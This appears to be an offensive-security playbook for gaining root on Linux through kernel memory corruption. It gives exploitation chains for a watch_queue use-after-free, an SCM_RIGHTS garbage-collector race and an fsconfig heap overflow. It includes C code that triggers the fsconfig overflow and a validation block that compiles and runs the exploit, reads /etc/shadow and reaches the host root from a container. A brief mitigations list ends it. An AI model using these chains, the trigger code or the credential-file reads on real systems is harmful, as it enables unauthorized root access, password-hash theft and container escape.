# Linux Kernel Memory Corruption Local Privilege Escalation

Kernel memory corruption bugs — UAF in subsystem cleanup paths, heap overflows in syscall handlers — allow unprivileged users to manipulate kernel heap, overwrite credential structures, escalate to root. Root causes: race conditions in ref-counted object lifecycle, integer overflows in size calculations bypassing bounds checks.

## Indicators

- Kernel version in affected range (check CVE advisory vs `uname -r`)
- Vulnerable subsystem enabled (`CONFIG_WATCH_QUEUE=y`, `AF_UNIX`, `fsconfig` syscall for kernels >= 5.1)
- Unprivileged user namespaces enabled (`sysctl kernel.unprivileged_userns_clone=1`) — required for some variants
- No kernel live-patch covering relevant CVE
- `/proc/kallsyms` or `/proc/slabinfo` accessible (heap spray tuning)

---

## Variant 1: watch_queue / pipe_buffer Use-After-Free

Race between `free_pipe_info()` (frees `pipe_buffer` array) and `post_one_notification()` (writes into it) → UAF on freed heap.

Chain:
1. Spray kernel heap w/ `pipe()` allocs → deterministic SLUB slab layout
2. Create pipe/watch_queue pairs; trigger notifications while closing pipe FDs → invoke `free_pipe_info()`
3. Win race window where notification writes into freed buffer
4. Respray heap (`msgsnd()`, `setxattr()`, `pipe()`) → reclaim freed slab w/ controlled data
5. Overlap w/ kernel `struct cred` fields (uid/gid → 0) or function ptrs → root shell

```bash
grep CONFIG_WATCH_QUEUE /boot/config-$(uname -r)
grep -r watch_queue /proc/kallsyms 2>/dev/null | head -5
cat /proc/slabinfo | head -20
id   # expect: uid=0(root) gid=0(root)
```

Limitations: race-based → multiple attempts; KASLR/SMEP/SMAP may need additional bypasses.

---

## Variant 2: SCM_RIGHTS GC Race Use-After-Free

`MSG_PEEK` in `recvmsg` increments file ref_count via `scm_fp_dup()` but doesn't decrement inflight count or clear skb → desynchronizes two counters GC relies on. Concurrent thread calls `recvmsg` (w/o `MSG_PEEK`) → clears `UNIXCB(skb).fp = NULL`; GC marks socket as garbage → `__skb_queue_purge` frees skb → dangling pointer = UAF.

Techniques:
- `MSG_PEEK` race — bypasses GC synchronization
- Ref count manipulation via crafted fd passing → specific inflight/ref_count states trick GC
- Large number of "fake garbage" sockets delay GC → widen race window (evade `BUG_ON` timing check)
- ARM64: achieves arb kernel r/w despite UAO protections

```bash
uname -r
grep -i af_unix /proc/net/protocols
id   # uid=0(root)
```

Prereqs: unprivileged local code exec, no special privileges. Fix adds `spin_lock/unlock(&unix_gc_lock)` in MSG_PEEK path.

---

## Variant 3: fsconfig Heap Overflow (Integer Overflow → Container Escape)

`legacy_parse_param()` in `fs/fs_context.c`: `len = 1 + param->size` where `param->size` is `uint32_t`. `param->size ≈ UINT_MAX` → `len` wraps to 0 → bypasses bounds check `len > PAGE_SIZE - 2 - size` → `memcpy` writes `param->size` bytes past 4K `kmalloc-4k` slab → corrupts adjacent kernel objects.

`fsconfig` w/ `FSCONFIG_SET_STRING` reaches this path for any legacy-mount filesystem (ext4, 9p, etc.) on kernels >= 5.1. `CAP_SYS_ADMIN` in user namespace suffices; unprivileged userns enabled by default on many distros.

```c
#define _GNU_SOURCE
#include <sys/syscall.h>
#include <stdio.h>
#include <stdlib.h>

#define __NR_fsconfig 431
#define __NR_fsopen  430
#define FSCONFIG_SET_STRING 1

#define fsopen(name, flags)              syscall(__NR_fsopen, name, flags)
#define fsconfig(fd, cmd, key, val, aux) syscall(__NR_fsconfig, fd, cmd, key, val, aux)

int main(void) {
    char* val = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
    int fd = fsopen("ext4", 0);
    if (fd < 0) { perror("fsopen"); exit(-1); }
    for (int i = 0; i < 5000; i++) {
        fsconfig(fd, FSCONFIG_SET_STRING, "\x00", val, 0);
    }
    return 0;
}
```

```bash
uname -r
sysctl kernel.unprivileged_userns_clone
cat /proc/kallsyms | grep legacy_parse_param
unshare --user --map-root-user ./exploit  # container escape variant
```

---

## Validation

```bash
uname -r
grep CONFIG_WATCH_QUEUE /boot/config-$(uname -r)
sysctl kernel.unprivileged_userns_clone
cat /proc/net/protocols | grep -i unix
ls /sys/kernel/livepatch/ 2>/dev/null

gcc -o exploit exploit.c -lpthread && ./exploit
id   # uid=0(root) gid=0(root)
cat /etc/shadow | head -5
ls /proc/1/root/  # container escape: host root from within exploit
```

---

## Key Takeaways

- Race conditions in kernel cleanup paths = persistent UAF source; subsystems managing ref-counted objects across threads (GC, pipe teardown, socket cleanup) = high-value targets
- Integer overflows in size calcs before `kmalloc`/`memcpy` = recurring pattern; user-controlled size w/o type-checked bounds validation = potentially exploitable
- Unprivileged user namespaces lower exploitation bar for namespace-scoped `CAP_SYS_ADMIN` vulns → exploitable by any local user on default-configured distros
- Container escape = direct consequence of kernel-level exploits; namespace isolation provides no protection once kernel memory corrupted
- Mitigations: patch promptly; `sysctl -w kernel.unprivileged_userns_clone=0`; kernel lockdown; KASLR/SMEP/SMAP/KPTI as defense-in-depth
